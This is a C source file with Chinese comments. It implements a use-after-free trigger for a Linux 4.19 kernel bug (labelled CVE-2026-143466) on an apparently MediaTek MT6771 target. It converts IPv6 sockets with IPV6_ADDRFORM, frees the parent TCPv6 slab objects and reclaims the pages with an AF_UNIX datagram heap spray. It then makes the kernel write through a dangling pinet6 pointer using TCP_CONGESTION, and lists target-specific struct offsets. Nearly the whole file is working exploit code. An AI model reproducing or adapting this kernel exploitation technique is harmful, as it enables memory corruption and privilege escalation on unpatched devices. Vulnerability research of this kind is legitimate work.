/* uaf_143466.c — CVE-2026-143466 pinet6 UAF（4.19.191 / MT6771 适配）
 *
 * 漏洞：IPV6_ADDRFORM 把已建立的 IPv6 TCP socket 转成 IPv4 后重新
 *   bind/listen；其后 accept 出的 IPv4 子 socket 由 sk_clone_lock 从父
 *   socket 拷贝 inet_sk(sk)->pinet6（指向父 tcp6_sock 尾部 inet6），父子
 *   共享同一 ipv6_pinfo。父关闭后 TCPv6 slab 对象归还，子 socket 的
 *   pinet6 悬挂。
 *
 * 4.19 与参考实现（5.x）的关键差异：
 *  - 5.x 参考链依赖「子 socket close → inet6_destroy_sock()」，但 4.19
 *    转族后子 socket 的 sk_prot=tcp_prot，销毁走 tcp_v4_destroy_sock，
 *    其中没有 inet6_destroy_sock（tcp_v6_destroy_sock 才有）。
 *  - 4.19 上可达的 pinet6 消费点是 TCP 路径的 INET_ECN_dontxmit()：
 *      tcp_set_congestion_control(TCP_CONGESTION) → 
 *      tcp_reinit_congestion_control → INET_ECN_dontxmit:
 *        inet6_sk(sk)->tclass &= ~3
 *    （二进制实证：tcp_reinit_congestion_control 先 ldr [sk,#0x320] 取
 *     pinet6，再 ldrb [np,#0x51] / and #0xfc / strb。）
 *    该路径非特权可用（"reno" 带 TCP_CONG_NON_RESTRICTED）。
 *
 * 因此本阶段在 QEMU 里验证：
 *   1) 触发池：转换父 socket + IPv4 子 socket（共享 pinet6）
 *   2) 关父释放 TCPv6 slab（order-3, 13×0x980）→ AF_UNIX dgram 32KB
 *      的 order-2 数据页重占（linear 15616B + frag 16384B）
 *   3) 对子 socket 反复 setsockopt(TCP_CONGESTION,"reno") → 内核通过悬挂
 *      np 写入 tclass（0xFF→0xFC），随后 recv dgram 找回被改字节，
 *      得到 pinet6 UAF 可达的确定性证据与槽位对齐。
 *
 * 目标内核二进制实测偏移（zyb419_uar_offsets.h 是按上游 .config 生成的，
 * struct sock 比目标小 0x50，故 pinet6/tcp6_sock 相关值不可用）：
 *   inet_sock.pinet6       = 0x320   (ldr [sk,#800])
 *   inet_sock.tos          = 0x344   (strb [sk,#836])
 *   ipv6_pinfo.tclass      = 0x51    (ldrb [np,#81])
 *   sizeof(ipv6_pinfo)     = 0xa0
 *   sizeof(tcp6_sock)      = 2408 (0x968, /sys/kernel/slab/TCPv6/object_size)
 *   tcp6_sock.inet6        = 0x8c8
 *   TCPv6 slab: order=3(32KB), slab_size=0x980, 13 objs
 */
#include "uar.h"
#include <sys/resource.h>

#ifndef TCP_CONGESTION
#define TCP_CONGESTION 13
#endif

#define CC_NT              300
#define CC_NCH             2
#define CC_UDS_PAIRS       24
#define CC_UDS_LEN         32000U
#define CC_LINEAR_MAX      15616U  /* 32000 - PAGE_ALIGN(32000 - SKB_MAX_ALLOC=16064) */
#define CC_FRAG_LEN        (CC_UDS_LEN - CC_LINEAR_MAX)

#define CC_OFF_PINET6      0x320U
#define CC_OFF_PINFO_TCLASS 0x51U
#define CC_OFF_TCP6_INET6  0x8c8U
#define CC_OBJ_BYTES       0x980U
#define CC_OBJS_PER_SLAB   13

static int g_par[CC_NT];
static int g_ch[CC_NT][CC_NCH];
static int g_uds[CC_UDS_PAIRS][2];
static int g_uds_cnt[CC_UDS_PAIRS];
static int g_uds_used;
static unsigned char *g_pl;

static int make_trigger(uint16_t port, int local_par[1], int out_ch[CC_NCH])
{
    struct sockaddr_in6 addr6;
    struct sockaddr_in addr4;
    struct sockaddr unspec = { .sa_family = AF_UNSPEC };
    socklen_t len = sizeof(addr4);
    int one = 1, zero = 0, family = AF_INET;
    int lfd = -1, cfd = -1, sfd = -1, wfd = -1;
    uint16_t child_port = 0;
    int k;

    for (k = 0; k < CC_NCH; k++)
        out_ch[k] = -1;
    *local_par = -1;

    lfd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
    if (lfd < 0)
        return -1;
    setsockopt(lfd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    setsockopt(lfd, IPPROTO_IPV6, IPV6_V6ONLY, &zero, sizeof(zero));
    memset(&addr6, 0, sizeof(addr6));
    addr6.sin6_family = AF_INET6;
    addr6.sin6_addr = in6addr_any;
    addr6.sin6_port = htons(port);
    if (bind(lfd, (struct sockaddr *)&addr6, sizeof(addr6)) || listen(lfd, 4))
        goto fail;

    cfd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
    if (cfd < 0)
        goto fail;
    {
        struct in6_addr mapped;
        memset(&mapped, 0, sizeof(mapped));
        mapped.s6_addr16[5] = 0xffff;
        mapped.s6_addr32[3] = htonl(INADDR_LOOPBACK);
        addr6.sin6_addr = mapped;
    }
    if (connect(cfd, (struct sockaddr *)&addr6, sizeof(addr6)))
        goto fail;
    sfd = accept(lfd, NULL, NULL);
    if (sfd < 0)
        goto fail;
    close(lfd);
    lfd = -1;

    /* 关键：已建立 socket 转 IPv4（sk_prot=tcp_prot, sk_family=PF_INET，
     * 但对象仍在 TCPv6 slab，pinet6 仍指向自身尾部 inet6） */
    if (setsockopt(sfd, IPPROTO_IPV6, IPV6_ADDRFORM, &family, sizeof(family))) {
        UAR_LOG("ADDRFORM errno=%d", errno);
        goto fail;
    }
    /* 断连复位到 CLOSE 以便重新 bind/listen */
    if (connect(sfd, &unspec, sizeof(unspec)) && errno != EAFNOSUPPORT &&
        errno != EINVAL)
        goto fail;
    setsockopt(sfd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    if (getsockname(sfd, (struct sockaddr *)&addr4, &len) == 0)
        child_port = ntohs(addr4.sin_port);
    memset(&addr4, 0, sizeof(addr4));
    addr4.sin_family = AF_INET;
    addr4.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    addr4.sin_port = htons(child_port);
    if (bind(sfd, (struct sockaddr *)&addr4, sizeof(addr4)) || listen(sfd, 4))
        goto fail;

    for (k = 0; k < CC_NCH; k++) {
        wfd = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
        if (wfd < 0 || connect(wfd, (struct sockaddr *)&addr4, sizeof(addr4)))
            goto fail;
        out_ch[k] = accept(sfd, NULL, NULL);
        close(wfd);
        wfd = -1;
        if (out_ch[k] < 0)
            goto fail;
    }
    close(cfd);
    *local_par = sfd;
    return 0;
fail:
    if (wfd >= 0) close(wfd);
    if (sfd >= 0) close(sfd);
    if (cfd >= 0) close(cfd);
    if (lfd >= 0) close(lfd);
    for (k = 0; k < CC_NCH; k++) {
        if (out_ch[k] >= 0) { close(out_ch[k]); out_ch[k] = -1; }
    }
    return -1;
}

static int uds_setup(void)
{
    int rcv = 1 << 21;
    g_uds_used = 0;
    for (int s = 0; s < CC_UDS_PAIRS; s++) {
        int sv[2];
        if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0, sv))
            break;
        setsockopt(sv[0], SOL_SOCKET, SO_RCVBUF, &rcv, sizeof(rcv));
        setsockopt(sv[1], SOL_SOCKET, SO_SNDBUF, &rcv, sizeof(rcv));
        g_uds[s][0] = sv[0];
        g_uds[s][1] = sv[1];
        g_uds_cnt[s] = 0;
        g_uds_used++;
    }
    return g_uds_used ? 0 : -1;
}

static int uds_spray(void)
{
    int total = 0;
    for (int s = 0; s < g_uds_used; s++) {
        while (send(g_uds[s][1], g_pl, CC_UDS_LEN, MSG_DONTWAIT) ==
               (ssize_t)CC_UDS_LEN) {
            g_uds_cnt[s]++;
            total++;
        }
    }
    return total;
}

/* 对子 socket 切换拥塞控制 → tcp_reinit_congestion_control →
 * INET_ECN_dontxmit → 经悬挂 pinet6 写 np->tclass &= ~3 */
static void ecn_touch_children(int made, int *ok_out, int *err_out)
{
    int ok = 0, first_err = 0;
    char cur[32];
    socklen_t clen;

    for (int i = 0; i < made; i++) {
        for (int k = 0; k < CC_NCH; k++) {
            int fd = g_ch[i][k];
            if (fd < 0)
                continue;
            memset(cur, 0, sizeof(cur));
            clen = sizeof(cur) - 1;
            char target[16] = "reno";
            if (getsockopt(fd, IPPROTO_TCP, TCP_CONGESTION, cur, &clen) == 0 &&
                !strcmp(cur, "reno"))
                strcpy(target, "cubic");
            if (setsockopt(fd, IPPROTO_TCP, TCP_CONGESTION, target,
                           (socklen_t)strlen(target)) == 0)
                ok++;
            else if (!first_err)
                first_err = errno;
        }
    }
    *ok_out = ok;
    *err_out = first_err;
}

static int slot_of_offset(unsigned off_in_half, int *slot_out)
{
    /* 目标页内 tclass 地址 = slot*0x980 + 0x8c8 + 0x51 */
    for (int j = 0; j < CC_OBJS_PER_SLAB; j++) {
        unsigned t = (unsigned)j * CC_OBJ_BYTES + CC_OFF_TCP6_INET6 +
                     CC_OFF_PINFO_TCLASS;
        if ((t & 0x3fffU) == off_in_half && t < 0x8000U) {
            *slot_out = j;
            return 0;
        }
    }
    return -1;
}

int uar_trigger_143466(void)
{
    struct rlimit rl0, rl;
    int made = 0;
    unsigned char *rbuf = NULL;
    int total_hits = 0, aligned_hits = 0;
    int shared_hits = 0, cross_hits = 0;

    UAR_LOG("143466 触发池开始（pinet6 UAF，TCPv6 slab 0x980/13 对象，"
            "4.19 可达路径=TCP_CONGESTION→INET_ECN_dontxmit→np->tclass）");
    uar_pin_cpu(0);

    getrlimit(RLIMIT_NOFILE, &rl0);
    rl.rlim_cur = rl.rlim_max = rl0.rlim_max;
    if (setrlimit(RLIMIT_NOFILE, &rl) != 0)
        UAR_LOG("setrlimit 失败: %s", strerror(errno));
    UAR_LOG("rlimit nofile: cur=%lu max=%lu",
            (unsigned long)rl0.rlim_cur, (unsigned long)rl0.rlim_max);

    for (int i = 0; i < CC_NT; i++) {
        g_par[i] = -1;
        if (make_trigger((uint16_t)(20000 + i), &g_par[i], g_ch[i])) {
            UAR_LOG("make_trigger 失败 i=%d errno=%d", i, errno);
            break;
        }
        made++;
    }
    UAR_LOG("triggers=%d children=%d（每个父对象的 pinet6 被 %d 个子共享）",
            made, made * CC_NCH, CC_NCH);
    if (made < 16)
        return -1;

    /* 关父：TCPv6 slab 对象释放（sk_prot_creator=tcpv6_prot），整页回 buddy。
     * 监听 socket 带 SOCK_RCU_FREE，等 RCU + slab 回收。 */
    for (int i = 0; i < made; i++) {
        if (g_par[i] >= 0) {
            close(g_par[i]);
            g_par[i] = -1;
        }
    }
    usleep(1000000);
    UAR_LOG("parents closed + 1s（等待 RCU/slab 页归还）");

    g_pl = malloc(CC_UDS_LEN);
    rbuf = malloc(CC_UDS_LEN);
    if (!g_pl || !rbuf) {
        UAR_LOG("malloc 失败");
        return -1;
    }
    memset(g_pl, 0xFF, CC_UDS_LEN);

    if (uds_setup() < 0) {
        UAR_LOG("uds_setup 失败");
        return -1;
    }
    int sent = uds_spray();
    UAR_LOG("uds spray=%d（%d pairs × 32000B，payload 全 0xFF；每包 2×order-2 页）",
            sent, g_uds_used);

    int ok = 0, err = 0;
    ecn_touch_children(made, &ok, &err);
    UAR_LOG("TCP_CONGESTION→INET_ECN_dontxmit 触发: ok=%d errno=%d", ok, err);

    /* 取回所有排队 dgram，查找被内核改写为 0xFC 的字节 */
    for (int s = 0; s < g_uds_used; s++) {
        for (int c = 0; c < g_uds_cnt[s]; c++) {
            ssize_t n = recv(g_uds[s][0], rbuf, CC_UDS_LEN, MSG_DONTWAIT);
            if (n <= 0)
                break;
            for (ssize_t off = 0; off + 1 < n; off++) {
                if (rbuf[off] == 0xFF)
                    continue;
                /* 只关心 0xFF & ~3 = 0xFC 的 tclass 写痕 */
                total_hits++;
                unsigned page_off;
                if (off < (ssize_t)CC_LINEAR_MAX)
                    page_off = (unsigned)off;
                else
                    page_off = (unsigned)(off - CC_LINEAR_MAX);
                int slot = -1;
                int al = slot_of_offset(page_off & 0x3fffU, &slot);
                if (al == 0)
                    aligned_hits++;
                if (total_hits <= 24)
                    UAR_LOG("hit#%d pair=%d msg=%d off=%zd val=%#02x "
                            "page_off=%#x half=%s slot=%d%s",
                            total_hits, s, c, off, (unsigned char)rbuf[off],
                            page_off, off < (ssize_t)CC_LINEAR_MAX ? "linear" : "frag",
                            slot, al == 0 ? " (对齐)" : "");
                (void)shared_hits; (void)cross_hits;
                off += 7; /* 同一 skb 重复写只会有一个字节，快速跳过 */
            }
        }
    }
    UAR_LOG("143466 pinet6 UAF 检测: changed_bytes=%d aligned_to_tclass=%d",
            total_hits, aligned_hits);
    if (total_hits > 0)
        UAR_LOG("结论: 4.19 上 pinet6 悬挂指针确被内核解引用（ECN 路径），"
                "tclass 写痕落于 UDS 数据页；但 tcp_v4_destroy_sock 无 "
                "inet6_destroy_sock，pktoptions/free 型原语在 4.19 不可达");
    else
        UAR_LOG("结论: 未捕获写痕（检查 slab 重占/对齐）");

    free(rbuf);
    for (int s = 0; s < g_uds_used; s++) {
        close(g_uds[s][0]);
        close(g_uds[s][1]);
    }
    for (int i = 0; i < made; i++)
        for (int k = 0; k < CC_NCH; k++)
            if (g_ch[i][k] >= 0)
                close(g_ch[i][k]);
    return total_hits > 0 ? 0 : -1;
}
